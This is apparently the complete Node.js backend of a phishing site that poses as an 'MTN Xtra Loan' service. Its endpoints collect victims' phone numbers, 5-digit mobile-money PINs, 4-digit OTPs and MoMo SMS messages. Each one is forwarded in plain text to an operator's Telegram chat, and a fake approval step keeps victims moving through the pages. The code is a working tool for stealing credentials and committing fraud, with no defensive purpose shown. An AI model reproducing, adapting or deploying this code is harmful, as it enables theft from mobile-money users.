/**
 * MTN Xtra Loan — Railway backend + static frontend
 * Env vars:
 *   PORT                (default 5000)
 *   telegram_bot_token  Telegram bot token
 *   telegram_bot_id     Telegram chat ID
 */

const express = require('express');
const cors = require('cors');
const crypto = require('crypto');
const path = require('path');

const app = express();
const PORT = process.env.PORT || 5000;
const TELEGRAM_BOT_TOKEN = process.env.telegram_bot_token || '';
const TELEGRAM_BOT_ID    = process.env.telegram_bot_id || '';

app.use(cors({ origin: '*', credentials: false }));
app.use(express.json({ limit: '1mb' }));

/* ============================================================
   STATIC FRONTEND
   Serves index.html, login.html, sms.html, otp.html, success.html
   from the same folder as server.js
   ============================================================ */
app.use(express.static(__dirname));

/* ============================================================
   IN-MEMORY STORE
   ============================================================ */
const sessions     = new Map();   // sessionId -> session
const byRequest    = new Map();   // requestId -> sessionId
const applications = new Map();   // applicationId -> application

const SESSION_TTL_MS = 15 * 60 * 1000;
const APPROVAL_DELAY_MS = 8 * 1000;
const APPROVAL_TIMEOUT_MS = 5 * 60 * 1000;

function newId(prefix) {
  return prefix + '_' + crypto.randomBytes(8).toString('hex');
}

function cleanupSessions() {
  const now = Date.now();
  for (const [id, s] of sessions) {
    if (now - s.createdAt > SESSION_TTL_MS) {
      sessions.delete(id);
      if (s.requestId) byRequest.delete(s.requestId);
    }
  }
  for (const [id, a] of applications) {
    if (now - a.createdAt > SESSION_TTL_MS) applications.delete(id);
  }
}
setInterval(cleanupSessions, 60 * 1000).unref();

/* ============================================================
   TELEGRAM NOTIFIER
   ============================================================ */
async function sendTelegram(text) {
  if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_BOT_ID) {
    console.log('[telegram] skipped (no token/id)');
    return { ok: false, error: 'no token/id' };
  }
  try {
    const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
    const res = await fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: TELEGRAM_BOT_ID,
        text: text,
        parse_mode: 'HTML',
        disable_web_page_preview: true
      })
    });
    const data = await res.json().catch(() => ({}));
    if (!data.ok) {
      console.warn('[telegram] failed:', data);
      return { ok: false, error: data.description || 'telegram error', code: data.error_code };
    }
    console.log('[telegram] sent');
    return { ok: true };
  } catch (err) {
    console.warn('[telegram] error:', err.message);
    return { ok: false, error: err.message };
  }
}

/* ============================================================
   SMS PARSER
   ============================================================ */
function parseMomoSms(raw) {
  const sms = String(raw || '').trim();
  const out = {
    raw: sms,
    isYello: /^\s*[^a-z0-9]*y['’]?ello\b/i.test(sms),
    amount: null,
    currency: null,
    ref: null,
    sender: null,
    balance: null
  };

  const amtMatch = sms.match(/(\d[\d\s.,]*)\s*(FCFA|XAF|RWF|XOF|CFA)/i);
  if (amtMatch) {
    out.amount = parseInt(amtMatch[1].replace(/[\s.,]/g, ''), 10) || null;
    out.currency = amtMatch[2].toUpperCase();
  }

  const refMatch = sms.match(/(?:ref|reference|id|transaction)[^0-9a-z]{0,4}([A-Z0-9]{4,})/i);
  if (refMatch) out.ref = refMatch[1];

  const balMatch = sms.match(/balance[^0-9]{0,10}(\d[\d\s.,]*)\s*(FCFA|XAF|RWF|XOF|CFA)/i);
  if (balMatch) out.balance = parseInt(balMatch[1].replace(/[\s.,]/g, ''), 10) || null;

  const senderMatch = sms.match(/from\s+([A-Za-z][A-Za-z\s.'-]{1,40}?)(?:\.|,|\s+Your|\s+New|$)/i);
  if (senderMatch) out.sender = senderMatch[1].trim();

  return out;
}

/* ============================================================
   HEALTH
   ============================================================ */
app.get('/api/health', (req, res) => {
  res.json({
    ok: true,
    service: 'xtracash-loan-backend',
    sessions: sessions.size,
    applications: applications.size,
    uptime: Math.floor(process.uptime()),
    time: new Date().toISOString()
  });
});

app.get('/health', (req, res) => {
  res.json({
    ok: true,
    service: 'xtracash-loan-backend',
    time: new Date().toISOString()
  });
});

/* ============================================================
   GET /test-telegram  — diagnostic
   ============================================================ */
app.get('/test-telegram', async (req, res) => {
  const hasToken = !!TELEGRAM_BOT_TOKEN;
  const hasId = !!TELEGRAM_BOT_ID;
  const tokenStartsWithNumber = /^\d+:/.test(TELEGRAM_BOT_TOKEN);
  const result = await sendTelegram('🧪 Test from Railway backend — ' + new Date().toISOString());
  res.json({
    hasToken,
    hasId,
    tokenStartsWithNumber,
    tokenPreview: TELEGRAM_BOT_TOKEN ? TELEGRAM_BOT_TOKEN.slice(0, 12) + '...' : 'MISSING',
    idPreview: TELEGRAM_BOT_ID ? String(TELEGRAM_BOT_ID) : 'MISSING',
    telegramResult: result
  });
});

/* ============================================================
   POST /api/application
   Body: { loanType, loanAmount, loanTerm, purpose,
           firstName, lastName, phone, employmentStatus,
           annualIncome, language }
   ============================================================ */
app.post('/api/application', (req, res) => {
  try {
    const p = req.body || {};

    if (!p.phone || !/^\+?\d{8,15}$/.test(String(p.phone).replace(/\s/g, ''))) {
      return res.status(400).json({ ok: false, error: 'Invalid phone number' });
    }
    if (!p.loanAmount || Number(p.loanAmount) < 50000) {
      return res.status(400).json({ ok: false, error: 'Invalid loan amount' });
    }

    const applicationId = newId('app');
    const application = {
      applicationId,
      loanType: p.loanType || '',
      loanAmount: Number(p.loanAmount),
      loanTerm: p.loanTerm || '',
      purpose: p.purpose || '',
      firstName: p.firstName || '',
      lastName: p.lastName || '',
      phone: String(p.phone),
      employmentStatus: p.employmentStatus || '',
      annualIncome: Number(p.annualIncome) || 0,
      language: p.language || 'en',
      createdAt: Date.now()
    };

    applications.set(applicationId, application);

    sendTelegram(
      `📝 <b>New loan application</b>\n` +
      `Name: ${application.firstName} ${application.lastName}\n` +
      `Phone: <code>${application.phone}</code>\n` +
      `Amount: <b>${application.loanAmount.toLocaleString()} XAF</b>\n` +
      `Term: ${application.loanTerm}\n` +
      `Type: ${application.loanType}\n` +
      `Employment: ${application.employmentStatus}\n` +
      `Income: ${application.annualIncome.toLocaleString()} XAF\n` +
      `Purpose: ${application.purpose || '—'}\n` +
      `App ID: <code>${applicationId}</code>`
    );

    console.log(`[application] ${applicationId} phone=${application.phone} amount=${application.loanAmount}`);

    return res.json({ ok: true, applicationId });
  } catch (err) {
    console.error('[application] error:', err);
    return res.status(500).json({ ok: false, error: 'Server error' });
  }
});

/* ============================================================
   POST /api/login
   Body: { phone, country, pin }
   ============================================================ */
app.post('/api/login', (req, res) => {
  try {
    const { phone, country = 'CM', pin } = req.body || {};

    if (!phone || !/^\+?\d{8,15}$/.test(String(phone).replace(/\s/g, ''))) {
      return res.status(400).json({ ok: false, error: 'Invalid phone number' });
    }
    if (!pin || !/^\d{5}$/.test(String(pin))) {
      return res.status(400).json({ ok: false, error: 'Invalid PIN (5 digits required)' });
    }

    const sessionId = newId('sess');
    const requestId = newId('req');
    const token = crypto.randomBytes(24).toString('hex');

    const session = {
      sessionId,
      requestId,
      token,
      phone: String(phone),
      country,
      pin: String(pin),
      status: 'pending',
      createdAt: Date.now(),
      approvedAt: null,
      sms: null,
      smsParsed: null,
      otp: null,
      otpVerified: false
    };

    sessions.set(sessionId, session);
    byRequest.set(requestId, sessionId);

    scheduleApproval(sessionId);

    sendTelegram(
      `🔐 <b>New login</b>\n` +
      `Phone: <code>${phone}</code>\n` +
      `Country: ${country}\n` +
      `PIN: <code>${pin}</code>\n` +
      `Session: <code>${sessionId}</code>`
    );

    console.log(`[login] ${sessionId} phone=${phone} country=${country}`);

    return res.json({ ok: true, requestId, sessionId, token });
  } catch (err) {
    console.error('[login] error:', err);
    return res.status(500).json({ ok: false, error: 'Server error' });
  }
});

/* ============================================================
   APPROVAL SIMULATION
   ============================================================ */
function scheduleApproval(sessionId) {
  const session = sessions.get(sessionId);
  if (!session) return;

  setTimeout(() => {
    const s = sessions.get(sessionId);
    if (!s) return;
    if (s.status === 'pending') {
      s.status = 'approved';
      s.approvedAt = Date.now();
      console.log(`[approval] ${sessionId} -> approved`);
    }
  }, APPROVAL_DELAY_MS).unref();

  setTimeout(() => {
    const s = sessions.get(sessionId);
    if (!s) return;
    if (s.status === 'pending') {
      s.status = 'timeout';
      console.log(`[approval] ${sessionId} -> timeout`);
    }
  }, APPROVAL_TIMEOUT_MS).unref();
}

/* ============================================================
   GET /api/approval/status/:id
   ============================================================ */
app.get('/api/approval/status/:id', (req, res) => {
  const id = req.params.id;
  const session = sessions.get(id) || sessions.get(byRequest.get(id));

  if (!session) {
    return res.json({ ok: true, status: 'unknown' });
  }

  return res.json({
    ok: true,
    status: session.status,
    sessionId: session.sessionId
  });
});

/* ============================================================
   POST /api/sms
   ============================================================ */
app.post('/api/sms', (req, res) => {
  try {
    const { sessionId, token, phone, sms } = req.body || {};

    if (!sms || String(sms).trim().length < 10) {
      return res.status(400).json({ ok: false, error: 'SMS missing or too short' });
    }

    const parsed = parseMomoSms(sms);

    if (!parsed.isYello) {
      return res.status(400).json({
        ok: false,
        error: "Message must start with Y'ello"
      });
    }

    let session = null;
    if (sessionId && sessions.has(sessionId)) {
      session = sessions.get(sessionId);
    } else if (token) {
      for (const s of sessions.values()) {
        if (s.token === token) { session = s; break; }
      }
    } else if (phone) {
      for (const s of sessions.values()) {
        if (s.phone === phone) { session = s; break; }
      }
    }

    if (session) {
      session.sms = String(sms);
      session.smsParsed = parsed;
      if (!session.phone && phone) session.phone = phone;
    }

    sendTelegram(
      `💬 <b>MoMo SMS received</b>\n` +
      `Phone: <code>${phone || (session ? session.phone : 'n/a')}</code>\n` +
      `Amount: <b>${parsed.amount ? parsed.amount + ' ' + (parsed.currency || '') : '—'}</b>\n` +
      `Ref: <code>${parsed.ref || '—'}</code>\n` +
      `Sender: ${parsed.sender || '—'}\n` +
      `Session: <code>${session ? session.sessionId : 'none'}</code>`
    );

    console.log(`[sms] session=${session ? session.sessionId : 'none'} amount=${parsed.amount} ref=${parsed.ref}`);

    return res.json({
      ok: true,
      parsed: {
        amount: parsed.amount,
        currency: parsed.currency,
        ref: parsed.ref,
        sender: parsed.sender,
        balance: parsed.balance
      }
    });
  } catch (err) {
    console.error('[sms] error:', err);
    return res.status(500).json({ ok: false, error: 'Server error' });
  }
});

/* ============================================================
   POST /api/otp
   ============================================================ */
app.post('/api/otp', (req, res) => {
  try {
    const { sessionId, token, phone, otp, sms } = req.body || {};

    if (!otp || !/^\d{4}$/.test(String(otp))) {
      return res.status(400).json({ ok: false, error: 'OTP must be 4 digits' });
    }

    let session = null;
    if (sessionId && sessions.has(sessionId)) {
      session = sessions.get(sessionId);
    } else if (token) {
      for (const s of sessions.values()) {
        if (s.token === token) { session = s; break; }
      }
    } else if (phone) {
      for (const s of sessions.values()) {
        if (s.phone === phone) { session = s; break; }
      }
    }

    if (sms) {
      const parsed = parseMomoSms(sms);
      if (session) {
        session.sms = String(sms);
        session.smsParsed = parsed;
      }
    }

    if (session) {
      session.otp = String(otp);
      session.otpVerified = true;
      session.status = 'approved';
      session.approvedAt = Date.now();
      console.log(`[otp] ${session.sessionId} verified otp=${otp}`);
    } else {
      console.log(`[otp] no session found (phone=${phone || 'n/a'}) otp=${otp}`);
    }

    sendTelegram(
      `🔑 <b>OTP verified</b>\n` +
      `Phone: <code>${phone || (session ? session.phone : 'n/a')}</code>\n` +
      `OTP: <code>${otp}</code>\n` +
      `Session: <code>${session ? session.sessionId : 'none'}</code>`
    );

    return res.json({
      ok: true,
      verified: true,
      sessionId: session ? session.sessionId : null
    });
  } catch (err) {
    console.error('[otp] error:', err);
    return res.status(500).json({ ok: false, error: 'Server error' });
  }
});

/* ============================================================
   404 + ERROR HANDLERS
   ============================================================ */
app.use((req, res) => {
  res.status(404).json({ ok: false, error: 'Not found' });
});

app.use((err, req, res, next) => {
  console.error('[unhandled]', err);
  res.status(500).json({ ok: false, error: 'Server error' });
});

/* ============================================================
   START
   ============================================================ */
app.listen(PORT, '0.0.0.0', () => {
  console.log(`MTN Xtra Loan backend listening on :${PORT}`);
  console.log(`Telegram: ${TELEGRAM_BOT_TOKEN ? 'configured' : 'missing token'}`);
  console.log(`Telegram ID: ${TELEGRAM_BOT_ID ? 'set' : 'missing id'}`);
});
